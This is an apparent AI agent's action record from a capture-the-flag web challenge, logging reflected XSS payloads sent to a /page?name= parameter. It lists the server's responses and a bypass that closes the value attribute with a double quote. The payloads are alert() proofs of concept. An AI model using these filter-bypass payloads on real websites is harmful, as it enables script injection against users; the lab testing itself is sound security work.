# Action Call Record

## Action

- Name: output_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"output_evidence","evidence":"## /page?name= XSS 反射确认与过滤规则\n\n主体: GET /page?name= 注入点\n动作: 批量发送5组绕过单引号过滤的Payload变体\n观测:\n1. `\"\u003e\u003csvg/onload=alert(/XSS/)\u003e` → 200, value=\"\"\u003e\u003csvg/onload=alert(/XSS/)\u003e\"\u003e 标签完整突破属性边界\n2. `\"\u003e\u003cdetails/open/ontoggle=alert(/XSS/)\u003e` → 200, value=\"\"\u003e\u003cdetails/open/ontoggle=alert(/XSS/)\u003e\"\u003e 同样突破\n3. `\u003csvg/onload=alert(document.domain)\u003e` → 200, 但被包裹在value=\"...\"内未突破\n4. `\"\u003e\u003csvg/onload=alert(String.fromCharCode(88,83,83))\u003e` → 500 Internal Server Error (括号嵌套触发后端异常)\n5. `\"\u003e\u003cimg/src=x onerror=alert(/XSS/)\u003e` → 400 Bad Request (空格导致HTTP解析失败)\n控制含义:\n- 双引号闭合(\"\u003e\u003c)可成功突破value属性边界，使SVG/DETAILS标签进入HTML正文\n- 服务端过滤单引号但不编码双引号和尖括号\n- Payload中不能含未编码空格(需用/或%20替代)\n- String.fromCharCode长表达式触发500，需简化payload\n- 下一步：用浏览器访问 `\"\u003e\u003csvg/onload=alert(/XSS/)\u003e` URL验证JS执行并获取flag","identifier":"xss_bypass_reflection_confirmed","next_movements":[{"id":"retry_bypass_payloads","op":"done"},{"content":"使用do_http_request发送原始报文验证\"\u003e\u003csvg/onload=alert(/XSS/)\u003e的完整响应，确认HTML结构可执行","id":"browser_verify_xss_exec","op":"add"}]}
```

